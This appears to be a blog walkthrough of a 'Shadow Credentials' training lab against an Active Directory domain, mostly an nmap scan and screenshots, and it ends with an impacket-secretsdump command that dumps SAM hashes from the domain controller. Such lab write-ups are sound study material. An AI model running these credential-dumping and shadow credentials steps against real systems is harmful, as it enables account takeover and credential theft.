---
title: Shadow Credentials Walkthrough
description: "Shadow Credentials lab walkthrough:"
date: 2026-12-30 12:46:00 +0000
categories: [HackSmarter]
tags: [Linux, Joomla, ]
media_subpath: /assets/img/shadow_credentials-walkthrough/
render_with_liquid: false
---

## Machine Specific Checklist

---

## Enumeration
### Nmap Output

```
# Nmap 7.99 scan initiated Wed Dec 30 11:20:02 2026 as: /usr/lib/nmap/nmap -vvv -p 53,88,135,139,389,445,464,593,636,3269,3268,3389,5985,9389,49664,49667,49669,58175,58177,58188,58211,58249,59778 -sV -v -A -Pn -oN nmap.txt 10.1.162.198
Nmap scan report for 10.1.162.198
Host is up, received user-set (0.24s latency).
Scanned at 2026-12-30 11:20:03 UTC for 124s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-30 11:20:11Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: shadowcred.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=EC2AMAZ-N00SC0L.shadowcred.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:EC2AMAZ-N00SC0L.shadowcred.local
| Issuer: commonName=ShadowCred-CA/domainComponent=shadowcred
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-15T17:48:54
| Not valid after:  2027-12-15T17:48:54
| MD5:     4765 cce9 a19d 3f0a 210b a00a bf86 96f8
| SHA-1:   d816 c01e ef94 b838 8ef4 11c8 4ecb 2081 9193 3d30
| SHA-256: 9f10 3c8b 4d8d 489b 1e91 1644 ace0 045f fdbf 8835 cea6 147e e9a2 153b 9fc3 f605
| -----BEGIN CERTIFICATE-----
| MIIGYjCCBUqgAwIBAgITGQAAAAJjNMd3+UwGOQAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBLMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGjAYBgoJkiaJk/IsZAEZFgpzaGFk
| b3djcmVkMRYwFAYDVQQDEw1TaGFkb3dDcmVkLUNBMB4XDTI2MTIxNTE3NDg1NFoX
| DTI3MTIxNTE3NDg1NFowKzEpMCcGA1UEAxMgRUMyQU1BWi1OMDBTQzBMLnNoYWRv
| d2NyZWQubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQCsxquw
| KPbLbvdVd6rofau+Xkb6vv4eEUAP4LQgkltl3OF0UxxGEWtrhNVKBaFPbFX6UNLU
| XRDMjkx2S8a+hw34+mRMbTorpaUxgX3paBlc+vtvoe//HC/iYde2+pbqaaYxmtHK
| z3Huf80ohpKvVkRWkJ/RNQyjWbB6vX7wIR05pBT16TSpFD29nUQLb0m/rWTPBaym
| t8kD5CJ6MW5EJ2/qK5z4EL1F/lTN573Gj5re7uxjUJILHCQBWSmSnvRhdCy/3AkO
| G5vGpjV/XBnI5TWNXpvsu2ZWh5roWdURw++gaR2YIVROnF5MHl1+COqIXwjE1KFw
| /9B+yhqnwFWVccnRAgMBAAGjggNdMIIDWTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBt
| AGEAaQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIG
| CCsGAQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqG
| SIb3DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFl
| AwQBLTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3
| DQMHMB0GA1UdDgQWBBRvGvjJvWH4HqwG2LEFrGsDiFnRnjAfBgNVHSMEGDAWgBQ8
| 1RBpY0ZroaCDGgFdajQyjKEi/jCB2AYDVR0fBIHQMIHNMIHKoIHHoIHEhoHBbGRh
| cDovLy9DTj1TaGFkb3dDcmVkLUNBLENOPUVDMkFNQVotTjAwU0MwTCxDTj1DRFAs
| Q049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29uZmln
| dXJhdGlvbixEQz1zaGFkb3djcmVkLERDPWxvY2FsP2NlcnRpZmljYXRlUmV2b2Nh
| dGlvbkxpc3Q/YmFzZT9vYmplY3RDbGFzcz1jUkxEaXN0cmlidXRpb25Qb2ludDCB
| xAYIKwYBBQUHAQEEgbcwgbQwgbEGCCsGAQUFBzAChoGkbGRhcDovLy9DTj1TaGFk
| b3dDcmVkLUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1T
| ZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPXNoYWRvd2NyZWQsREM9bG9jYWw/
| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo
| b3JpdHkwTAYDVR0RBEUwQ6AfBgkrBgEEAYI3GQGgEgQQWdO4fxC4CEamfLG6XRDx
| coIgRUMyQU1BWi1OMDBTQzBMLnNoYWRvd2NyZWQubG9jYWwwTQYJKwYBBAGCNxkC
| BEAwPqA8BgorBgEEAYI3GQIBoC4ELFMtMS01LTIxLTE2NDU3MTI0MDQtNjI3NDIw
| NzE2LTMzMDI5NDE4OS0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQCQ2KCyunYi3JAi
| s1zDA1DfRNZB/ImyBbTeiZ5cxqCH4jJ10o/mYjQCv7bVQg5bD9VbvTByCSkeX7Ql
| Up/H9SpMMHMAWJ0V7FghgldqMNuagDpZMUEIRMM4YFE9itCdtMpJzDij++JFpJ8T
| vU4HaSukJVkOX189IErtO7oZK6/FgSgmZNSKhzyT87TFNHj7VLGbpy+E0tEABi4i
| HHLL4TLQgSUKRtgGTmWZ5Hu6gSSvglMv6zRoBrLQBobCqV+ZR1jbvVHljCoPQJ5C
| L10avU7R/vF9o9vshjLVkiE3fZ1MmJzeETb7KZXvj3wWDUs8fu5smOp95839OL45
| b/ERxHC1
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: shadowcred.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=EC2AMAZ-N00SC0L.shadowcred.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:EC2AMAZ-N00SC0L.shadowcred.local
| Issuer: commonName=ShadowCred-CA/domainComponent=shadowcred
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-15T17:48:54
| Not valid after:  2027-12-15T17:48:54
| MD5:     4765 cce9 a19d 3f0a 210b a00a bf86 96f8
| SHA-1:   d816 c01e ef94 b838 8ef4 11c8 4ecb 2081 9193 3d30
| SHA-256: 9f10 3c8b 4d8d 489b 1e91 1644 ace0 045f fdbf 8835 cea6 147e e9a2 153b 9fc3 f605
| -----BEGIN CERTIFICATE-----
| MIIGYjCCBUqgAwIBAgITGQAAAAJjNMd3+UwGOQAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBLMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGjAYBgoJkiaJk/IsZAEZFgpzaGFk
| b3djcmVkMRYwFAYDVQQDEw1TaGFkb3dDcmVkLUNBMB4XDTI2MTIxNTE3NDg1NFoX
| DTI3MTIxNTE3NDg1NFowKzEpMCcGA1UEAxMgRUMyQU1BWi1OMDBTQzBMLnNoYWRv
| d2NyZWQubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQCsxquw
| KPbLbvdVd6rofau+Xkb6vv4eEUAP4LQgkltl3OF0UxxGEWtrhNVKBaFPbFX6UNLU
| XRDMjkx2S8a+hw34+mRMbTorpaUxgX3paBlc+vtvoe//HC/iYde2+pbqaaYxmtHK
| z3Huf80ohpKvVkRWkJ/RNQyjWbB6vX7wIR05pBT16TSpFD29nUQLb0m/rWTPBaym
| t8kD5CJ6MW5EJ2/qK5z4EL1F/lTN573Gj5re7uxjUJILHCQBWSmSnvRhdCy/3AkO
| G5vGpjV/XBnI5TWNXpvsu2ZWh5roWdURw++gaR2YIVROnF5MHl1+COqIXwjE1KFw
| /9B+yhqnwFWVccnRAgMBAAGjggNdMIIDWTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBt
| AGEAaQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIG
| CCsGAQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqG
| SIb3DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFl
| AwQBLTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3
| DQMHMB0GA1UdDgQWBBRvGvjJvWH4HqwG2LEFrGsDiFnRnjAfBgNVHSMEGDAWgBQ8
| 1RBpY0ZroaCDGgFdajQyjKEi/jCB2AYDVR0fBIHQMIHNMIHKoIHHoIHEhoHBbGRh
| cDovLy9DTj1TaGFkb3dDcmVkLUNBLENOPUVDMkFNQVotTjAwU0MwTCxDTj1DRFAs
| Q049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29uZmln
| dXJhdGlvbixEQz1zaGFkb3djcmVkLERDPWxvY2FsP2NlcnRpZmljYXRlUmV2b2Nh
| dGlvbkxpc3Q/YmFzZT9vYmplY3RDbGFzcz1jUkxEaXN0cmlidXRpb25Qb2ludDCB
| xAYIKwYBBQUHAQEEgbcwgbQwgbEGCCsGAQUFBzAChoGkbGRhcDovLy9DTj1TaGFk
| b3dDcmVkLUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1T
| ZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPXNoYWRvd2NyZWQsREM9bG9jYWw/
| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo
| b3JpdHkwTAYDVR0RBEUwQ6AfBgkrBgEEAYI3GQGgEgQQWdO4fxC4CEamfLG6XRDx
| coIgRUMyQU1BWi1OMDBTQzBMLnNoYWRvd2NyZWQubG9jYWwwTQYJKwYBBAGCNxkC
| BEAwPqA8BgorBgEEAYI3GQIBoC4ELFMtMS01LTIxLTE2NDU3MTI0MDQtNjI3NDIw
| NzE2LTMzMDI5NDE4OS0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQCQ2KCyunYi3JAi
| s1zDA1DfRNZB/ImyBbTeiZ5cxqCH4jJ10o/mYjQCv7bVQg5bD9VbvTByCSkeX7Ql
| Up/H9SpMMHMAWJ0V7FghgldqMNuagDpZMUEIRMM4YFE9itCdtMpJzDij++JFpJ8T
| vU4HaSukJVkOX189IErtO7oZK6/FgSgmZNSKhzyT87TFNHj7VLGbpy+E0tEABi4i
| HHLL4TLQgSUKRtgGTmWZ5Hu6gSSvglMv6zRoBrLQBobCqV+ZR1jbvVHljCoPQJ5C
| L10avU7R/vF9o9vshjLVkiE3fZ1MmJzeETb7KZXvj3wWDUs8fu5smOp95839OL45
| b/ERxHC1
|_-----END CERTIFICATE-----
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: shadowcred.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=EC2AMAZ-N00SC0L.shadowcred.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:EC2AMAZ-N00SC0L.shadowcred.local
| Issuer: commonName=ShadowCred-CA/domainComponent=shadowcred
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-15T17:48:54
| Not valid after:  2027-12-15T17:48:54
| MD5:     4765 cce9 a19d 3f0a 210b a00a bf86 96f8
| SHA-1:   d816 c01e ef94 b838 8ef4 11c8 4ecb 2081 9193 3d30
| SHA-256: 9f10 3c8b 4d8d 489b 1e91 1644 ace0 045f fdbf 8835 cea6 147e e9a2 153b 9fc3 f605
| -----BEGIN CERTIFICATE-----
| MIIGYjCCBUqgAwIBAgITGQAAAAJjNMd3+UwGOQAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBLMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGjAYBgoJkiaJk/IsZAEZFgpzaGFk
| b3djcmVkMRYwFAYDVQQDEw1TaGFkb3dDcmVkLUNBMB4XDTI2MTIxNTE3NDg1NFoX
| DTI3MTIxNTE3NDg1NFowKzEpMCcGA1UEAxMgRUMyQU1BWi1OMDBTQzBMLnNoYWRv
| d2NyZWQubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQCsxquw
| KPbLbvdVd6rofau+Xkb6vv4eEUAP4LQgkltl3OF0UxxGEWtrhNVKBaFPbFX6UNLU
| XRDMjkx2S8a+hw34+mRMbTorpaUxgX3paBlc+vtvoe//HC/iYde2+pbqaaYxmtHK
| z3Huf80ohpKvVkRWkJ/RNQyjWbB6vX7wIR05pBT16TSpFD29nUQLb0m/rWTPBaym
| t8kD5CJ6MW5EJ2/qK5z4EL1F/lTN573Gj5re7uxjUJILHCQBWSmSnvRhdCy/3AkO
| G5vGpjV/XBnI5TWNXpvsu2ZWh5roWdURw++gaR2YIVROnF5MHl1+COqIXwjE1KFw
| /9B+yhqnwFWVccnRAgMBAAGjggNdMIIDWTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBt
| AGEAaQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIG
| CCsGAQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqG
| SIb3DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFl
| AwQBLTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3
| DQMHMB0GA1UdDgQWBBRvGvjJvWH4HqwG2LEFrGsDiFnRnjAfBgNVHSMEGDAWgBQ8
| 1RBpY0ZroaCDGgFdajQyjKEi/jCB2AYDVR0fBIHQMIHNMIHKoIHHoIHEhoHBbGRh
| cDovLy9DTj1TaGFkb3dDcmVkLUNBLENOPUVDMkFNQVotTjAwU0MwTCxDTj1DRFAs
| Q049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29uZmln
| dXJhdGlvbixEQz1zaGFkb3djcmVkLERDPWxvY2FsP2NlcnRpZmljYXRlUmV2b2Nh
| dGlvbkxpc3Q/YmFzZT9vYmplY3RDbGFzcz1jUkxEaXN0cmlidXRpb25Qb2ludDCB
| xAYIKwYBBQUHAQEEgbcwgbQwgbEGCCsGAQUFBzAChoGkbGRhcDovLy9DTj1TaGFk
| b3dDcmVkLUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1T
| ZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPXNoYWRvd2NyZWQsREM9bG9jYWw/
| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo
| b3JpdHkwTAYDVR0RBEUwQ6AfBgkrBgEEAYI3GQGgEgQQWdO4fxC4CEamfLG6XRDx
| coIgRUMyQU1BWi1OMDBTQzBMLnNoYWRvd2NyZWQubG9jYWwwTQYJKwYBBAGCNxkC
| BEAwPqA8BgorBgEEAYI3GQIBoC4ELFMtMS01LTIxLTE2NDU3MTI0MDQtNjI3NDIw
| NzE2LTMzMDI5NDE4OS0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQCQ2KCyunYi3JAi
| s1zDA1DfRNZB/ImyBbTeiZ5cxqCH4jJ10o/mYjQCv7bVQg5bD9VbvTByCSkeX7Ql
| Up/H9SpMMHMAWJ0V7FghgldqMNuagDpZMUEIRMM4YFE9itCdtMpJzDij++JFpJ8T
| vU4HaSukJVkOX189IErtO7oZK6/FgSgmZNSKhzyT87TFNHj7VLGbpy+E0tEABi4i
| HHLL4TLQgSUKRtgGTmWZ5Hu6gSSvglMv6zRoBrLQBobCqV+ZR1jbvVHljCoPQJ5C
| L10avU7R/vF9o9vshjLVkiE3fZ1MmJzeETb7KZXvj3wWDUs8fu5smOp95839OL45
| b/ERxHC1
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: shadowcred.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=EC2AMAZ-N00SC0L.shadowcred.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:EC2AMAZ-N00SC0L.shadowcred.local
| Issuer: commonName=ShadowCred-CA/domainComponent=shadowcred
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-15T17:48:54
| Not valid after:  2027-12-15T17:48:54
| MD5:     4765 cce9 a19d 3f0a 210b a00a bf86 96f8
| SHA-1:   d816 c01e ef94 b838 8ef4 11c8 4ecb 2081 9193 3d30
| SHA-256: 9f10 3c8b 4d8d 489b 1e91 1644 ace0 045f fdbf 8835 cea6 147e e9a2 153b 9fc3 f605
| -----BEGIN CERTIFICATE-----
| MIIGYjCCBUqgAwIBAgITGQAAAAJjNMd3+UwGOQAAAAAAAjANBgkqhkiG9w0BAQsF
| ADBLMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGjAYBgoJkiaJk/IsZAEZFgpzaGFk
| b3djcmVkMRYwFAYDVQQDEw1TaGFkb3dDcmVkLUNBMB4XDTI2MTIxNTE3NDg1NFoX
| DTI3MTIxNTE3NDg1NFowKzEpMCcGA1UEAxMgRUMyQU1BWi1OMDBTQzBMLnNoYWRv
| d2NyZWQubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQCsxquw
| KPbLbvdVd6rofau+Xkb6vv4eEUAP4LQgkltl3OF0UxxGEWtrhNVKBaFPbFX6UNLU
| XRDMjkx2S8a+hw34+mRMbTorpaUxgX3paBlc+vtvoe//HC/iYde2+pbqaaYxmtHK
| z3Huf80ohpKvVkRWkJ/RNQyjWbB6vX7wIR05pBT16TSpFD29nUQLb0m/rWTPBaym
| t8kD5CJ6MW5EJ2/qK5z4EL1F/lTN573Gj5re7uxjUJILHCQBWSmSnvRhdCy/3AkO
| G5vGpjV/XBnI5TWNXpvsu2ZWh5roWdURw++gaR2YIVROnF5MHl1+COqIXwjE1KFw
| /9B+yhqnwFWVccnRAgMBAAGjggNdMIIDWTAvBgkrBgEEAYI3FAIEIh4gAEQAbwBt
| AGEAaQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIG
| CCsGAQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqG
| SIb3DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFl
| AwQBLTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3
| DQMHMB0GA1UdDgQWBBRvGvjJvWH4HqwG2LEFrGsDiFnRnjAfBgNVHSMEGDAWgBQ8
| 1RBpY0ZroaCDGgFdajQyjKEi/jCB2AYDVR0fBIHQMIHNMIHKoIHHoIHEhoHBbGRh
| cDovLy9DTj1TaGFkb3dDcmVkLUNBLENOPUVDMkFNQVotTjAwU0MwTCxDTj1DRFAs
| Q049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049U2VydmljZXMsQ049Q29uZmln
| dXJhdGlvbixEQz1zaGFkb3djcmVkLERDPWxvY2FsP2NlcnRpZmljYXRlUmV2b2Nh
| dGlvbkxpc3Q/YmFzZT9vYmplY3RDbGFzcz1jUkxEaXN0cmlidXRpb25Qb2ludDCB
| xAYIKwYBBQUHAQEEgbcwgbQwgbEGCCsGAQUFBzAChoGkbGRhcDovLy9DTj1TaGFk
| b3dDcmVkLUNBLENOPUFJQSxDTj1QdWJsaWMlMjBLZXklMjBTZXJ2aWNlcyxDTj1T
| ZXJ2aWNlcyxDTj1Db25maWd1cmF0aW9uLERDPXNoYWRvd2NyZWQsREM9bG9jYWw/
| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo
| b3JpdHkwTAYDVR0RBEUwQ6AfBgkrBgEEAYI3GQGgEgQQWdO4fxC4CEamfLG6XRDx
| coIgRUMyQU1BWi1OMDBTQzBMLnNoYWRvd2NyZWQubG9jYWwwTQYJKwYBBAGCNxkC
| BEAwPqA8BgorBgEEAYI3GQIBoC4ELFMtMS01LTIxLTE2NDU3MTI0MDQtNjI3NDIw
| NzE2LTMzMDI5NDE4OS0xMDAwMA0GCSqGSIb3DQEBCwUAA4IBAQCQ2KCyunYi3JAi
| s1zDA1DfRNZB/ImyBbTeiZ5cxqCH4jJ10o/mYjQCv7bVQg5bD9VbvTByCSkeX7Ql
| Up/H9SpMMHMAWJ0V7FghgldqMNuagDpZMUEIRMM4YFE9itCdtMpJzDij++JFpJ8T
| vU4HaSukJVkOX189IErtO7oZK6/FgSgmZNSKhzyT87TFNHj7VLGbpy+E0tEABi4i
| HHLL4TLQgSUKRtgGTmWZ5Hu6gSSvglMv6zRoBrLQBobCqV+ZR1jbvVHljCoPQJ5C
| L10avU7R/vF9o9vshjLVkiE3fZ1MmJzeETb7KZXvj3wWDUs8fu5smOp95839OL45
| b/ERxHC1
|_-----END CERTIFICATE-----
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: SHADOWCRED
|   NetBIOS_Domain_Name: SHADOWCRED
|   NetBIOS_Computer_Name: EC2AMAZ-N00SC0L
|   DNS_Domain_Name: shadowcred.local
|   DNS_Computer_Name: EC2AMAZ-N00SC0L.shadowcred.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-30T11:21:25+00:00
|_ssl-date: 2026-12-30T11:22:04+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=EC2AMAZ-N00SC0L.shadowcred.local
| Issuer: commonName=EC2AMAZ-N00SC0L.shadowcred.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-14T17:55:54
| Not valid after:  2027-06-15T17:55:54
| MD5:     c227 8d88 6d1f 013f c2a5 7780 0221 fa8f
| SHA-1:   738d 2624 d518 7e00 17e0 c85f a60d 4a18 fdbd 9dd1
| SHA-256: 4d5e 2247 1abd d8c0 e8f2 51ae 51f6 79af defe b37a f0ab a5d9 8f78 d6ba 7540 d56f
| -----BEGIN CERTIFICATE-----
| MIIDBDCCAeygAwIBAgIQRlnz4IDQRqFMhqVOI423uDANBgkqhkiG9w0BAQsFADAr
| MSkwJwYDVQQDEyBFQzJBTUFaLU4wMFNDMEwuc2hhZG93Y3JlZC5sb2NhbDAeFw0y
| NjEyMTQxNzU1NTRaFw0yNzA2MTUxNzU1NTRaMCsxKTAnBgNVBAMTIEVDMkFNQVot
| TjAwU0MwTC5zaGFkb3djcmVkLmxvY2FsMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A
| MIIBCgKCAQEAuke80qpowlL5PzPhY2OldqWwBbWfOtV7z+AYFxyVPgpi7wlpnEQr
| RYjwVJdOS5x4f5/rclLVZ3boOGtFZ4of9fEEQI2Me5YDmJrpv/Hw7Aya9CxyzNU7
| wTT8VNgWQGlS+kYif2L6szxqndapXg/Cvp3PH5k21AySjSXXGF3zaZIMvWkBHkJT
| JtHZPXDmFuoUu5P+R7QStkgwzGWQceMhEM0z+WgzGBv9oUkp3CnchD5N3m7H6Zog
| QO97JlcpRsBLe04CingWNNTT+htuPZUY6YXEOYaQ9QWITdzujNR5lEA1gsy6ebRT
| qPwif/twIHNJwVtM9nTbOp3FhHN9/uwphQIDAQABoyQwIjATBgNVHSUEDDAKBggr
| BgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJKoZIhvcNAQELBQADggEBAEaOSXNmyXI6
| YX9Xv4DUERLZTr3JJ/5DkyckXJDuHVUfuoWYzV6FSczr76YUmEZicgECKP+zcbQE
| vKO6rAG4BCFnSYhJxH9ilUBzxnOFsZZ8qXd0KmOf2rJNdoImV8EI/1djahXvUjz2
| uipQ95+OBnlsljnoLFQ5kAX5tt4Nj9fu08zS+GGUH3IcFpwfAnM/0044eb8Jqqkd
| iwC2h3fLveqDtnQkSSpJCC+hbzwarplTve15wT3sY1OWN8oqw4QJaUZvP/D2Mgxk
| b16nqMsml3L6EY54t9Hh1IP72u1JS7CIEhuzUjPb/qfdHXy1Y/rOORXJXRV46RsJ
| F06igdVXsIE=
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
58175/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
58177/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
58188/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
58211/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
58249/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
59778/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=12/30%OT=53%CT=%CU=%PV=Y%DS=3%DC=T%G=N%TM=6B34E95F%P=x86_64-pc-linux-gnu)
SEQ(SP=100%GCD=1%ISR=108%TI=I%TS=A)
SEQ(SP=107%GCD=1%ISR=10B%TI=I%TS=A)
OPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.007 days (since Wed Dec 30 11:11:28 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=263 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: EC2AMAZ-N00SC0L; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-30T11:21:25
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: mean: 0s, deviation: 0s, median: 0s
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 39924/tcp): CLEAN (Timeout)
|   Check 2 (port 30070/tcp): CLEAN (Timeout)
|   Check 3 (port 24280/udp): CLEAN (Timeout)
|   Check 4 (port 43102/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked

TRACEROUTE (using port 445/tcp)
HOP RTT       ADDRESS
1   246.61 ms 10.200.0.1
2   ...
3   247.98 ms 10.1.162.198

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Dec 30 11:22:07 2026 -- 1 IP address (1 host up) scanned in 125.21 seconds
```

![alt text](image.png)

![alt text](image-1.png)

![alt text](image-2.png)

![alt text](image-3.png)

![alt text](image-4.png)

Bloodhound Analysis

![alt text](image-5.png)

![alt text](image-6.png)

Shadow Creds

![alt text](image-7.png)

Failed so now we move to next which is genericall permission over PC

![alt text](image-8.png)

![alt text](image-9.png)

### Shadow Credentials via Certipy-ad

![alt text](image-10.png)

![alt text](image-11.png)

Verified

![alt text](image-12.png)

![alt text](image-13.png)

```
┌──(root㉿kali)-[/home/…/HackingPlatforms/hacksmart/Guided_Labs/Shadow_Credentials]
└─# impacket-secretsdump -k -no-pass shadowcred.local/mike.chen@EC2AMAZ-N00SC0L.shadowcred.local
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x2f5cf5395a5701ec477113f258f0410e
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
